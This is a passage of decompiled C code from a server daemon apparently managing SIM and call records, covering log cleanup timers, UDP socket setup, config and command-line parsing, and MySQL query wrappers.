  return iVar1;
}



/* FUNCTION delete_logs @ 08050ef6 */

void delete_logs(xchanged *xchanged)

{
  time_t tVar1;
  timer_conflict *ptVar2;
  DB_RES *res;
  DB_ROW ppcVar3;
  int local_10;
  
                    /* Unresolved local var: int sock@[???]
                       Unresolved local var: int delete_time@[???]
                       Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???] */
  local_10 = 0x15180;
  tVar1 = time((time_t *)0x0);
  dlog(0,"delete_logs","bottom.c",0x5bb,"delete logs:%d",tVar1);
  if (xchanged->delete_logs_timer == (timer_conflict *)0x0) {
    ptVar2 = (timer_conflict *)_create_timer(86400000,xchanged,delete_logs,"delete_logs");
    xchanged->delete_logs_timer = ptVar2;
  }
  else {
    db_query("insert into logs set log=\'delete logs\'");
    db_query("delete from logs where datediff( now( ) , date ) >10");
  }
  res = db_query_store_result("SELECT 101100-UNIX_TIMESTAMP(NOW())+UNIX_TIMESTAMP(DATE(NOW()))");
  if (res != (DB_RES *)0x0) {
    ppcVar3 = db_fetch_row(res);
    if (ppcVar3 != (DB_ROW)0x0) {
      local_10 = atoi(*ppcVar3);
    }
  }
  if (res != (DB_RES *)0x0) {
    db_free_result(res);
  }
  tVar1 = time((time_t *)0x0);
  dlog(0,"delete_logs","bottom.c",0x5c6,"next delete time:%ds,%d",local_10,tVar1);
  if (0x15180 < local_10) {
    local_10 = local_10 + -0x15180;
  }
  set_timer_interval(xchanged->delete_logs_timer,local_10 * 1000);
  start_timer(xchanged->delete_logs_timer,1);
  return;
}



/* FUNCTION set_timer_interval @ 08051067 */

void set_timer_interval(timer_conflict *timer,uint32_t interval)

{
  timer->interval = interval;
  return;
}



/* FUNCTION bottom_svr_init @ 08051074 */

int bottom_svr_init(xchanged *xchanged,int svrport)

{
  uint16_t uVar1;
  int iVar2;
  timer_conflict *ptVar3;
  sockaddr local_20;
  int local_10;
  
                    /* Unresolved local var: sockaddr_in server@[???]
                       Unresolved local var: int sock@[???]
                       Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???] */
  machine_data_init();
  db_query("update system set bottom_alive=0");
  db_query("update sim_team set status=\'\'");
  db_query("insert into logs set log=\'xchanged start\'");
  if (disable_delete_log == 0) {
    delete_logs(xchanged);
  }
  month_reset_check(xchanged);
  local_20.sa_data[2] = '\0';
  local_20.sa_data[3] = '\0';
  local_20.sa_data[4] = '\0';
  local_20.sa_data[5] = '\0';
  local_20.sa_data[6] = '\0';
  local_20.sa_data[7] = '\0';
  local_20.sa_data[8] = '\0';
  local_20.sa_data[9] = '\0';
  local_20.sa_data[10] = '\0';
  local_20.sa_data[0xb] = '\0';
  local_20.sa_data[0xc] = '\0';
  local_20.sa_data[0xd] = '\0';
  local_20.sa_family = 2;
  local_20.sa_data[0] = '\0';
  local_20.sa_data[1] = '\0';
  local_10 = socket(2,2,0);
  if (local_10 < 0) {
    WriteToLog("bottom_svr_init","bottom.c",0x5df,"socket create error:%m");
                    /* WARNING: Subroutine does not return */
    exit(-1);
  }
  local_20.sa_data._2_4_ = htonl(0);
  uVar1 = htons((uint16_t)svrport);
  local_20.sa_data[0] = (char)uVar1;
  local_20.sa_data[1] = (char)(uVar1 >> 8);
  iVar2 = bind(local_10,&local_20,0x10);
  if (iVar2 < 0) {
    WriteToLog("bottom_svr_init","bottom.c",0x5e6,"bind error:%m");
                    /* WARNING: Subroutine does not return */
    exit(-1);
  }
  register_sock(local_10,1,xchanged,bottom_callback);
  xchanged->sock = local_10;
  ptVar3 = (timer_conflict *)_create_timer(0x1e848,xchanged,ka_timeout,"ka_timeout");
  xchanged->ka_timer = ptVar3;
  ptVar3 = (timer_conflict *)_create_timer(3000,xchanged,sendto_cli,"sendto_cli");
  xchanged->resend_timer = ptVar3;
  ptVar3 = (timer_conflict *)_create_timer(60000,xchanged,recheck_init,"recheck_init");
  xchanged->recheck_init_timer = ptVar3;
  ptVar3 = (timer_conflict *)
           _create_timer(10000,xchanged,check_logout_timeout,"check_logout_timeout");
  xchanged->logout_timer = ptVar3;
  start_timer(xchanged->logout_timer,0xffffffff);
  return local_10;
}



/* FUNCTION WriteToLog @ 0805129c */

int WriteToLog(char *func,char *file,int line,char *fmt,...)

{
  char *pcVar1;
  undefined1 uStack00000014;
  char local_1056 [64];
  char local_1016 [4098];
  undefined1 *local_14;
  time_t local_10;
  tm *local_c;
  
                    /* Unresolved local var: time_t mytime@[???]
                       Unresolved local var: va_list ap@[???]
                       Unresolved local var: char[4098] buf@[???]
                       Unresolved local var: tm * l_time@[???]
                       Unresolved local var: char[64] filename@[???] */
  local_10 = time((time_t *)0x0);
  local_c = localtime(&local_10);
  local_14 = &uStack00000014;
  vsnprintf(local_1016,0x1001,fmt,local_14);
  pcVar1 = ctime(&local_10);
  fprintf(stderr,"%s(): %s: %d: %s: %s",func,file,line,local_1016,pcVar1);
  if (logfile != (char *)0x0) {
    snprintf(local_1056,0x40,"%s%04d%02d%02d",logfile,local_c->tm_year + 0x76c,local_c->tm_mon + 1,
             local_c->tm_mday);
    logp = (FILE *)fopen(local_1056,"a+");
    if (logp != (FILE *)0x0) {
      pcVar1 = ctime(&local_10);
      fprintf((FILE *)logp,"%s(): %s: %d: %s: %s",func,file,line,local_1016,pcVar1);
      fclose((FILE *)logp);
    }
  }
  return 0;
}



/* FUNCTION getcfg @ 08051425 */

void getcfg(char *file)

{
  int iVar1;
  byte *pbVar2;
  byte *pbVar3;
  bool bVar4;
  bool bVar5;
  undefined1 uVar6;
  bool bVar7;
  undefined1 uVar8;
  char local_2914 [3500];
  byte local_1b68 [3500];
  char local_dbc [3500];
  FILE *local_10;
  
                    /* Unresolved local var: FILE * fp@[???]
                       Unresolved local var: char[3500] buf@[???]
                       Unresolved local var: char[3500] tmpname@[???]
                       Unresolved local var: char[3500] tmpvalue@[???] */
  if (file != (char *)0x0) {
    cfgfile = file;
  }
  local_10 = fopen(cfgfile,"r");
  if (local_10 != (FILE *)0x0) {
    while( true ) {
      iVar1 = feof(local_10);
      uVar6 = 0;
      uVar8 = iVar1 == 0;
      if (!(bool)uVar8) break;
      memset(local_dbc,0,0xdac);
      memset(local_1b68,0,0xdac);
      memset(local_2914,0,0xdac);
      fgets(local_dbc,0xdac,local_10);
      fprintf(stderr,"read:%s",local_dbc);
      sscanf(local_dbc,"%[^=]=\'%[^\']\'",local_1b68,local_2914);
      iVar1 = 8;
      pbVar2 = local_1b68;
      pbVar3 = &DAT_0805ec2b;
      do {
        if (iVar1 == 0) break;
        iVar1 = iVar1 + -1;
        uVar6 = *pbVar2 < *pbVar3;
        uVar8 = *pbVar2 == *pbVar3;
        pbVar2 = pbVar2 + 1;
        pbVar3 = pbVar3 + 1;
      } while ((bool)uVar8);
      bVar4 = false;
      bVar7 = (!(bool)uVar6 && !(bool)uVar8) == (bool)uVar6;
      if (bVar7) {
        mysqlhost = strdup(local_2914);
      }
      else {
        iVar1 = 8;
        pbVar2 = local_1b68;
        pbVar3 = (byte *)"$dbuser";
        do {
          if (iVar1 == 0) break;
          iVar1 = iVar1 + -1;
          bVar4 = *pbVar2 < *pbVar3;
          bVar7 = *pbVar2 == *pbVar3;
          pbVar2 = pbVar2 + 1;
          pbVar3 = pbVar3 + 1;
        } while (bVar7);
        bVar5 = false;
        bVar4 = (!bVar4 && !bVar7) == bVar4;
        if (bVar4) {
          user = strdup(local_2914);
        }
        else {
          iVar1 = 6;
          pbVar2 = local_1b68;
          pbVar3 = &DAT_0805ec3b;
          do {
            if (iVar1 == 0) break;
            iVar1 = iVar1 + -1;
            bVar5 = *pbVar2 < *pbVar3;
            bVar4 = *pbVar2 == *pbVar3;
            pbVar2 = pbVar2 + 1;
            pbVar3 = pbVar3 + 1;
          } while (bVar4);
          bVar7 = false;
          bVar4 = (!bVar5 && !bVar4) == bVar5;
          if (bVar4) {
            password = strdup(local_2914);
          }
          else {
            iVar1 = 8;
            pbVar2 = local_1b68;
            pbVar3 = &DAT_0805ec41;
            do {
              if (iVar1 == 0) break;
              iVar1 = iVar1 + -1;
              bVar7 = *pbVar2 < *pbVar3;
              bVar4 = *pbVar2 == *pbVar3;
              pbVar2 = pbVar2 + 1;
              pbVar3 = pbVar3 + 1;
            } while (bVar4);
            bVar5 = false;
            bVar4 = (!bVar7 && !bVar4) == bVar7;
            if (bVar4) {
              dbname = strdup(local_2914);
            }
            else {
              iVar1 = 10;
              pbVar2 = local_1b68;
              pbVar3 = (byte *)"$msvrport";
              do {
                if (iVar1 == 0) break;
                iVar1 = iVar1 + -1;
                bVar5 = *pbVar2 < *pbVar3;
                bVar4 = *pbVar2 == *pbVar3;
                pbVar2 = pbVar2 + 1;
                pbVar3 = pbVar3 + 1;
              } while (bVar4);
              bVar7 = false;
              bVar4 = (!bVar5 && !bVar4) == bVar5;
              if (bVar4) {
                iVar1 = atoi(local_2914);
                svrport = (short)iVar1;
              }
              else {
                iVar1 = 0xc;
                pbVar2 = local_1b68;
                pbVar3 = &DAT_0805ec53;
                do {
                  if (iVar1 == 0) break;
                  iVar1 = iVar1 + -1;
                  bVar7 = *pbVar2 < *pbVar3;
                  bVar4 = *pbVar2 == *pbVar3;
                  pbVar2 = pbVar2 + 1;
                  pbVar3 = pbVar3 + 1;
                } while (bVar4);
                bVar5 = false;
                bVar4 = (!bVar7 && !bVar4) == bVar7;
                if (bVar4) {
                  iVar1 = atoi(local_2914);
                  phpport = (short)iVar1;
                }
                else {
                  iVar1 = 0xd;
                  pbVar2 = local_1b68;
                  pbVar3 = (byte *)"$disable_log";
                  do {
                    if (iVar1 == 0) break;
                    iVar1 = iVar1 + -1;
                    bVar5 = *pbVar2 < *pbVar3;
                    bVar4 = *pbVar2 == *pbVar3;
                    pbVar2 = pbVar2 + 1;
                    pbVar3 = pbVar3 + 1;
                  } while (bVar4);
                  bVar7 = false;
                  bVar4 = (!bVar5 && !bVar4) == bVar5;
                  if (bVar4) {
                    disable_log = atoi(local_2914);
                  }
                  else {
                    iVar1 = 0x15;
                    pbVar2 = local_1b68;
                    pbVar3 = (byte *)"$disable_call_record";
                    do {
                      if (iVar1 == 0) break;
                      iVar1 = iVar1 + -1;
                      bVar7 = *pbVar2 < *pbVar3;
                      bVar4 = *pbVar2 == *pbVar3;
                      pbVar2 = pbVar2 + 1;
                      pbVar3 = pbVar3 + 1;
                    } while (bVar4);
                    bVar5 = false;
                    bVar4 = (!bVar7 && !bVar4) == bVar7;
                    if (bVar4) {
                      disable_call_record = atoi(local_2914);
                    }
                    else {
                      iVar1 = 0x14;
                      pbVar2 = local_1b68;
                      pbVar3 = (byte *)"$disable_delete_log";
                      do {
                        if (iVar1 == 0) break;
                        iVar1 = iVar1 + -1;
                        bVar5 = *pbVar2 < *pbVar3;
                        bVar4 = *pbVar2 == *pbVar3;
                        pbVar2 = pbVar2 + 1;
                        pbVar3 = pbVar3 + 1;
                      } while (bVar4);
                      bVar7 = false;
                      bVar4 = (!bVar5 && !bVar4) == bVar5;
                      if (bVar4) {
                        disable_delete_log = atoi(local_2914);
                      }
                      else {
                        iVar1 = 0x11;
                        pbVar2 = local_1b68;
                        pbVar3 = (byte *)"$enable_call_log";
                        do {
                          if (iVar1 == 0) break;
                          iVar1 = iVar1 + -1;
                          bVar7 = *pbVar2 < *pbVar3;
                          bVar4 = *pbVar2 == *pbVar3;
                          pbVar2 = pbVar2 + 1;
                          pbVar3 = pbVar3 + 1;
                        } while (bVar4);
                        if ((!bVar7 && !bVar4) == bVar7) {
                          enable_call_log = atoi(local_2914);
                        }
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
    fclose(local_10);
  }
  return;
}



/* FUNCTION main @ 08051911 */

/* WARNING: Restarted to delay deadcode elimination for space: stack */

int main(int argc,char **argv)

{
  int iVar1;
  byte *pbVar2;
  byte *pbVar3;
  bool bVar4;
  bool bVar5;
  int local_28;
  int local_18;
  
                    /* Unresolved local var: int i@[???] */
  local_18 = 1;
  getcfg(cfgfile);
  do {
    if (argc <= local_18) {
      WriteToLog("main","main.c",0xc4,"svr start!");
      if (svrport == 0) {
        WriteToLog("main","main.c",0xc6,"error svr port");
        local_28 = -1;
      }
      else if (phpport == 0) {
        WriteToLog("main","main.c",0xcb,"error php port");
        local_28 = -1;
      }
      else {
        db_init();
        bottom_svr_init(xchanged,(int)svrport);
        phpco_svr_init(xchanged,(int)phpport);
        human_init();
        human_check();
        app_run();
        local_28 = 0;
      }
      return local_28;
    }
    bVar4 = CARRY4(local_18 * 4,(uint)argv);
    bVar5 = argv + local_18 == (char **)0x0;
    iVar1 = 3;
    pbVar2 = (byte *)argv[local_18];
    pbVar3 = &DAT_0805ecab;
    do {
      if (iVar1 == 0) break;
      iVar1 = iVar1 + -1;
      bVar4 = *pbVar2 < *pbVar3;
      bVar5 = *pbVar2 == *pbVar3;
      pbVar2 = pbVar2 + 1;
      pbVar3 = pbVar3 + 1;
    } while (bVar5);
    if ((!bVar4 && !bVar5) == bVar4) {
      local_18 = local_18 + 1;
      cfgfile = argv[local_18];
      getcfg(cfgfile);
    }
    else {
      bVar4 = CARRY4(local_18 * 4,(uint)argv);
      bVar5 = argv + local_18 == (char **)0x0;
      iVar1 = 3;
      pbVar2 = (byte *)argv[local_18];
      pbVar3 = &DAT_0805ecae;
      do {
        if (iVar1 == 0) break;
        iVar1 = iVar1 + -1;
        bVar4 = *pbVar2 < *pbVar3;
        bVar5 = *pbVar2 == *pbVar3;
        pbVar2 = pbVar2 + 1;
        pbVar3 = pbVar3 + 1;
      } while (bVar5);
      if ((!bVar4 && !bVar5) == bVar4) {
        local_18 = local_18 + 1;
        logfile = argv[local_18];
      }
      else {
        bVar4 = CARRY4(local_18 * 4,(uint)argv);
        bVar5 = argv + local_18 == (char **)0x0;
        iVar1 = 3;
        pbVar2 = (byte *)argv[local_18];
        pbVar3 = &DAT_0805ecb1;
        do {
          if (iVar1 == 0) break;
          iVar1 = iVar1 + -1;
          bVar4 = *pbVar2 < *pbVar3;
          bVar5 = *pbVar2 == *pbVar3;
          pbVar2 = pbVar2 + 1;
          pbVar3 = pbVar3 + 1;
        } while (bVar5);
        if ((!bVar4 && !bVar5) == bVar4) {
          local_18 = local_18 + 1;
          iVar1 = atoi(argv[local_18]);
          svrport = (short)iVar1;
        }
        else {
          bVar4 = CARRY4(local_18 * 4,(uint)argv);
          bVar5 = argv + local_18 == (char **)0x0;
          iVar1 = 3;
          pbVar2 = (byte *)argv[local_18];
          pbVar3 = &DAT_0805ecb4;
          do {
            if (iVar1 == 0) break;
            iVar1 = iVar1 + -1;
            bVar4 = *pbVar2 < *pbVar3;
            bVar5 = *pbVar2 == *pbVar3;
            pbVar2 = pbVar2 + 1;
            pbVar3 = pbVar3 + 1;
          } while (bVar5);
          if ((!bVar4 && !bVar5) == bVar4) {
            local_18 = local_18 + 1;
            iVar1 = atoi(argv[local_18]);
            phpport = (short)iVar1;
          }
          else {
            bVar4 = CARRY4(local_18 * 4,(uint)argv);
            bVar5 = argv + local_18 == (char **)0x0;
            iVar1 = 0xe;
            pbVar2 = (byte *)argv[local_18];
            pbVar3 = (byte *)"--disable_log";
            do {
              if (iVar1 == 0) break;
              iVar1 = iVar1 + -1;
              bVar4 = *pbVar2 < *pbVar3;
              bVar5 = *pbVar2 == *pbVar3;
              pbVar2 = pbVar2 + 1;
              pbVar3 = pbVar3 + 1;
            } while (bVar5);
            if ((!bVar4 && !bVar5) == bVar4) {
              disable_log = 1;
            }
            else {
              bVar4 = CARRY4(local_18 * 4,(uint)argv);
              bVar5 = argv + local_18 == (char **)0x0;
              iVar1 = 0x16;
              pbVar2 = (byte *)argv[local_18];
              pbVar3 = (byte *)"--disable_call_record";
              do {
                if (iVar1 == 0) break;
                iVar1 = iVar1 + -1;
                bVar4 = *pbVar2 < *pbVar3;
                bVar5 = *pbVar2 == *pbVar3;
                pbVar2 = pbVar2 + 1;
                pbVar3 = pbVar3 + 1;
              } while (bVar5);
              if ((!bVar4 && !bVar5) == bVar4) {
                disable_call_record = 1;
              }
              else {
                bVar4 = CARRY4(local_18 * 4,(uint)argv);
                bVar5 = argv + local_18 == (char **)0x0;
                iVar1 = 0x15;
                pbVar2 = (byte *)argv[local_18];
                pbVar3 = (byte *)"--disable_delete_log";
                do {
                  if (iVar1 == 0) break;
                  iVar1 = iVar1 + -1;
                  bVar4 = *pbVar2 < *pbVar3;
                  bVar5 = *pbVar2 == *pbVar3;
                  pbVar2 = pbVar2 + 1;
                  pbVar3 = pbVar3 + 1;
                } while (bVar5);
                if ((!bVar4 && !bVar5) == bVar4) {
                  disable_delete_log = 1;
                }
                else {
                  bVar4 = CARRY4(local_18 * 4,(uint)argv);
                  bVar5 = argv + local_18 == (char **)0x0;
                  iVar1 = 0x12;
                  pbVar2 = (byte *)argv[local_18];
                  pbVar3 = (byte *)"--enable_call_log";
                  do {
                    if (iVar1 == 0) break;
                    iVar1 = iVar1 + -1;
                    bVar4 = *pbVar2 < *pbVar3;
                    bVar5 = *pbVar2 == *pbVar3;
                    pbVar2 = pbVar2 + 1;
                    pbVar3 = pbVar3 + 1;
                  } while (bVar5);
                  if ((!bVar4 && !bVar5) == bVar4) {
                    enable_call_log = 1;
                  }
                  else {
                    bVar4 = CARRY4(local_18 * 4,(uint)argv);
                    bVar5 = argv + local_18 == (char **)0x0;
                    iVar1 = 3;
                    pbVar2 = (byte *)argv[local_18];
                    pbVar3 = &DAT_0805ed02;
                    do {
                      if (iVar1 == 0) break;
                      iVar1 = iVar1 + -1;
                      bVar4 = *pbVar2 < *pbVar3;
                      bVar5 = *pbVar2 == *pbVar3;
                      pbVar2 = pbVar2 + 1;
                      pbVar3 = pbVar3 + 1;
                    } while (bVar5);
                    if ((!bVar4 && !bVar5) == bVar4) {
                      fwrite("-f cfgfile -l logfile -p svrport -s phpport\n",1,0x2c,stderr);
                      return 0;
                    }
                    bVar4 = CARRY4(local_18 * 4,(uint)argv);
                    bVar5 = argv + local_18 == (char **)0x0;
                    iVar1 = 3;
                    pbVar2 = (byte *)argv[local_18];
                    pbVar3 = &DAT_0805ed35;
                    do {
                      if (iVar1 == 0) break;
                      iVar1 = iVar1 + -1;
                      bVar4 = *pbVar2 < *pbVar3;
                      bVar5 = *pbVar2 == *pbVar3;
                      pbVar2 = pbVar2 + 1;
                      pbVar3 = pbVar3 + 1;
                    } while (bVar5);
                    if ((!bVar4 && !bVar5) == bVar4) {
                      setenv("MALLOC_TRACE","memlog",1);
                      mtrace();
                    }
                    else {
                      fprintf(stderr,"unknow option: %s\n",argv[local_18]);
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
    local_18 = local_18 + 1;
  } while( true );
}



/* FUNCTION db_num_rows @ 08051e2c */

int db_num_rows(DB_RES *res)

{
  int local_8;
  
  if (res == (DB_RES *)0x0) {
    local_8 = 0;
  }
  else {
    local_8 = mysql_num_rows(res);
  }
  return local_8;
}



/* FUNCTION db_fetch_row @ 08051e54 */

DB_ROW db_fetch_row(DB_RES *res)

{
  DB_ROW local_8;
  
  if (res == (DB_RES *)0x0) {
    local_8 = (DB_ROW)0x0;
  }
  else {
    local_8 = (DB_ROW)mysql_fetch_row(res);
  }
  return local_8;
}



/* FUNCTION db_free_result @ 08051e7c */

void db_free_result(DB_RES *res)

{
  free_i = free_i + 1;
  dlog(0,"db_free_result","mysql.c",0x25,"free:%d, remain:%d",free_i,malloc_i - free_i);
  mysql_free_result(res);
  return;
}



/* FUNCTION db_close @ 08051ee7 */

void db_close(DB *conn)

{
  mysql_close(conn);
  return;
}



/* FUNCTION db_affected_rows @ 08051efa */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int db_affected_rows(void)

{
  int iVar1;
  
  iVar1 = mysql_affected_rows(&conn);
  return iVar1;
}



/* FUNCTION db_query @ 08051f0e */

int db_query(char *fmt,...)

{
  char cVar1;
  undefined4 uVar2;
  uint uVar3;
  char *pcVar4;
  undefined1 uStack00000008;
  int local_82c;
  char local_820 [2048];
  timeval local_20;
  timeval local_18;
  int local_10;
  int local_c;
  
                    /* Unresolved local var: int t@[???]
                       Unresolved local var: timeval t_start@[???]
                       Unresolved local var: timeval t_end@[???]
                       Unresolved local var: int t_cost@[???]
                       Unresolved local var: char[2048] query@[???]
                       Unresolved local var: va_list ap@[???] */
  memset(local_820,0,0x800);
  vsnprintf(local_820,0x800,fmt,&uStack00000008);
  gettimeofday(&local_18,(__timezone_ptr_t)0x0);
  uVar3 = 0xffffffff;
  pcVar4 = local_820;
  do {
    if (uVar3 == 0) break;
    uVar3 = uVar3 - 1;
    cVar1 = *pcVar4;
    pcVar4 = pcVar4 + 1;
  } while (cVar1 != '\0');
  local_10 = mysql_real_query(&conn,local_820,~uVar3 - 1);
  if (local_10 == 0) {
    gettimeofday(&local_20,(__timezone_ptr_t)0x0);
    local_c = local_20.tv_usec - local_18.tv_usec;
    if (local_c < 0) {
      local_c = local_c + 1000000;
    }
    if (1000 < local_c) {
      WriteToLog("db_query","mysql.c",0x4b,"large query:%d",local_c);
    }
    WriteToLog("db_query","mysql.c",0x4c,"cost: %ldus, ok:[%s]",local_c,local_820);
    local_82c = 0;
  }
  else {
    uVar2 = mysql_error(&conn);
    WriteToLog("db_query","mysql.c",0x42,"mysql error [%s] %s",local_820,uVar2);
    local_82c = -1;
  }
  return local_82c;
}



/* FUNCTION db_query_store_result @ 080520c1 */

DB_RES * db_query_store_result(char *fmt,...)

{
  undefined4 uVar1;
  undefined1 uStack00000008;
  DB_RES *local_828;
  char local_820 [2048];
  timeval local_20;
  timeval local_18;
  int local_10;
  DB_RES *local_c;
  int local_8;
  
                    /* Unresolved local var: int t@[???]
                       Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: timeval t_start@[???]
                       Unresolved local var: timeval t_end@[???]
                       Unresolved local var: int t_cost@[???]
                       Unresolved local var: char[2048] query@[???]
                       Unresolved local var: va_list ap@[???] */
  memset(local_820,0,0x800);
  vsnprintf(local_820,0x800,fmt,&uStack00000008);
  gettimeofday(&local_18,(__timezone_ptr_t)0x0);
  local_10 = mysql_query(&conn,local_820);
  if (local_10 == 0) {
    local_c = (DB_RES *)mysql_store_result(&conn);
    gettimeofday(&local_20,(__timezone_ptr_t)0x0);
    local_8 = local_20.tv_usec - local_18.tv_usec;
    if (local_8 < 0) {
      local_8 = local_8 + 1000000;
    }
    if (1000 < local_8) {
      WriteToLog("db_query_store_result","mysql.c",0x6c,"large query:%d",local_8);
    }
    WriteToLog("db_query_store_result","mysql.c",0x6d,"cost: %ldus, ok:[%s]",local_8,local_820);
    malloc_i = malloc_i + 1;
    dlog(0,"db_query_store_result","mysql.c",0x6e,"malloc:%d",malloc_i);
    local_828 = local_c;
  }
  else {
    uVar1 = mysql_error(&conn);
    WriteToLog("db_query_store_result","mysql.c",99,"mysql error [%s] %s",local_820,uVar1);
    local_828 = (DB_RES *)0x0;
  }
  return local_828;
}



/* FUNCTION db_query2 @ 08052292 */

int db_query2(char *fmt,...)

{
  char cVar1;
  undefined4 uVar2;
  uint uVar3;
  char *pcVar4;
  undefined1 uStack00000008;
  int local_82c;
  char local_820 [2048];
  timeval local_20;
  timeval local_18;
  int local_10;
  int local_c;
  
                    /* Unresolved local var: int t@[???]
                       Unresolved local var: timeval t_start@[???]
                       Unresolved local var: timeval t_end@[???]
                       Unresolved local var: int t_cost@[???]
                       Unresolved local var: char[2048] query@[???]
                       Unresolved local var: va_list ap@[???] */
  memset(local_820,0,0x800);
  vsnprintf(local_820,0x800,fmt,&uStack00000008);
  gettimeofday(&local_18,(__timezone_ptr_t)0x0);
  uVar3 = 0xffffffff;
  pcVar4 = local_820;
  do {
    if (uVar3 == 0) break;
    uVar3 = uVar3 - 1;
    cVar1 = *pcVar4;
    pcVar4 = pcVar4 + 1;
  } while (cVar1 != '\0');
  local_10 = mysql_real_query(&conn2,local_820,~uVar3 - 1);
  if (local_10 == 0) {
    gettimeofday(&local_20,(__timezone_ptr_t)0x0);
    local_c = local_20.tv_usec - local_18.tv_usec;
    if (local_c < 0) {
      local_c = local_c + 1000000;
    }
    if (1000 < local_c) {
      WriteToLog("db_query2","mysql.c",0x8e,"large query cost!!!:%d",local_c);
    }
    WriteToLog("db_query2","mysql.c",0x8f,"cost: %ldus, ok:[%s]",local_c,local_820);
    local_82c = 0;
  }
  else {
    uVar2 = mysql_error(&conn2);
    WriteToLog("db_query2","mysql.c",0x85,"mysql error [%s] %s",local_820,uVar2);
    local_82c = -1;
  }
  return local_82c;
}



/* FUNCTION db_query_store_result2 @ 08052445 */

DB_RES * db_query_store_result2(char *fmt,...)

{
  undefined4 uVar1;
  undefined1 uStack00000008;
  DB_RES *local_828;
  char local_820 [2048];
  timeval local_20;
  timeval local_18;
  int local_10;
  DB_RES *local_c;
  int local_8;
  
                    /* Unresolved local var: int t@[???]
                       Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: timeval t_start@[???]
                       Unresolved local var: timeval t_end@[???]
                       Unresolved local var: int t_cost@[???]
                       Unresolved local var: char[2048] query@[???]
                       Unresolved local var: va_list ap@[???] */
  memset(local_820,0,0x800);
  vsnprintf(local_820,0x800,fmt,&uStack00000008);
  gettimeofday(&local_18,(__timezone_ptr_t)0x0);
  local_10 = mysql_query(&conn2,local_820);
  if (local_10 == 0) {
    local_c = (DB_RES *)mysql_store_result(&conn2);
    gettimeofday(&local_20,(__timezone_ptr_t)0x0);
    local_8 = local_20.tv_usec - local_18.tv_usec;
    if (local_8 < 0) {
      local_8 = local_8 + 1000000;
    }
    if (1000 < local_8) {
      WriteToLog("db_query_store_result2","mysql.c",0xaf,"large query cost!!:%dus",local_8);
    }
    WriteToLog("db_query_store_result2","mysql.c",0xb0,"cost: %ldus, ok:[%s]",local_8,local_820);
    local_828 = local_c;
  }
  else {
    uVar1 = mysql_error(&conn2);
    WriteToLog("db_query_store_result2","mysql.c",0xa6,"mysql error [%s] %s",local_820,uVar1);
    local_828 = (DB_RES *)0x0;
  }
  return local_828;
}



/* FUNCTION db_init @ 080525d4 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int db_init(void)

{
  char cVar1;
  int iVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  uint uVar5;
  char *pcVar6;
  undefined1 local_1015;
  char local_1014 [4096];
  int local_14;
  
                    /* Unresolved local var: char[4096] sqlbuf@[???]
                       Unresolved local var: uchar reconnect@[???]
                       Unresolved local var: int t@[???] */
  memset(local_1014,0,0x1000);
  local_1015 = 1;
  while( true ) {
    mysql_init(&conn);
    iVar2 = mysql_real_connect(&conn,mysqlhost,user,password,dbname,dbport,0,0);
    if (iVar2 != 0) break;
    uVar3 = mysql_error(&conn);
    WriteToLog("db_init","mysql.c",0xc0,"Error connecting to database:%s",uVar3);
    mysql_close(&conn);
    sleep(5);
  }
  iVar2 = mysql_options(&conn,0x14,&local_1015);
  if (iVar2 == 0) {
    uVar3 = mysql_error(&conn);
    uVar4 = mysql_errno(&conn);
    WriteToLog("db_init","mysql.c",0xca,"Error %u: %s",uVar4,uVar3);
                    /* WARNING: Subroutine does not return */
    exit(1);
  }
  memset(local_1014,0,0x1000);
  builtin_strncpy(local_1014,"SET NAMES \'utf8\'",0x11);
  uVar5 = 0xffffffff;
  pcVar6 = local_1014;
  do {
    if (uVar5 == 0) break;
    uVar5 = uVar5 - 1;
    cVar1 = *pcVar6;
    pcVar6 = pcVar6 + 1;
  } while (cVar1 != '\0');
  local_14 = mysql_real_query(&conn,local_1014,~uVar5 - 1);
  if (local_14 != 0) {
    uVar3 = mysql_error(&conn);
    WriteToLog("db_init","mysql.c",0xd2,"set code error:%s[%s]",local_1014,uVar3);
  }
  mysql_init(&conn2);
  iVar2 = mysql_real_connect(&conn2,mysqlhost,user,password,dbname,dbport,0,0);
  if (iVar2 == 0) {
    uVar3 = mysql_error(&conn2);
    WriteToLog("db_init","mysql.c",0xd7,"Error connecting to database:%s\n",uVar3);
    mysql_close(&conn2);
    iVar2 = -1;
  }
  else {
    memset(local_1014,0,0x1000);
    builtin_strncpy(local_1014,"SET NAMES \'utf8\'",0x11);
    uVar5 = 0xffffffff;
    pcVar6 = local_1014;
    do {
      if (uVar5 == 0) break;
      uVar5 = uVar5 - 1;
      cVar1 = *pcVar6;
      pcVar6 = pcVar6 + 1;
    } while (cVar1 != '\0');
    local_14 = mysql_real_query(&conn2,local_1014,~uVar5 - 1);
    iVar2 = 0;
    if (local_14 != 0) {
      uVar3 = mysql_error(&conn2);
      iVar2 = WriteToLog("db_init","mysql.c",0xe0,"set code error:%s[%s]\n",local_1014,uVar3);
    }
  }
  return iVar2;
}



/* FUNCTION sendto_php @ 08052984 */

void sendto_php(xchanged *xchanged,char *buf,int len)

{
  ssize_t sVar1;
  
  sVar1 = sendto(xchanged->phpsock,buf,len,0x40,(sockaddr *)&xchanged->php_addr,
                 xchanged->php_addr_len);
  if (sVar1 < 0) {
    dlog(0,"sendto_php","phpco.c",0x12,"sendto error:%m");
  }
  xchanged->phpflag = 0;
  return;
}



/* FUNCTION handle_phpco_msg @ 08052a0a */

void handle_phpco_msg(xchanged *xchanged,uchar *buf,int len)

{
  int iVar1;
  byte *pbVar2;
  byte *pbVar3;
  byte *pbVar4;
  char *pcVar5;
  bool bVar6;
  bool bVar7;
  bool bVar8;
  int local_14;
  
                    /* Unresolved local var: uint32_t checksum@[???]
                       Unresolved local var: int i@[???]
                       Unresolved local var: uchar * p@[???] */
  for (local_14 = 0; local_14 < len; local_14 = local_14 + 1) {
    dlog(0,"handle_phpco_msg","phpco.c",0x21,&DAT_0805ef48,(int)(char)buf[local_14]);
  }
  if (*(int *)buf == 0x56781234) {
    bVar6 = (uchar *)0xfffffffb < buf;
    pbVar3 = buf + 4;
    bVar8 = pbVar3 == (byte *)0x0;
    iVar1 = 6;
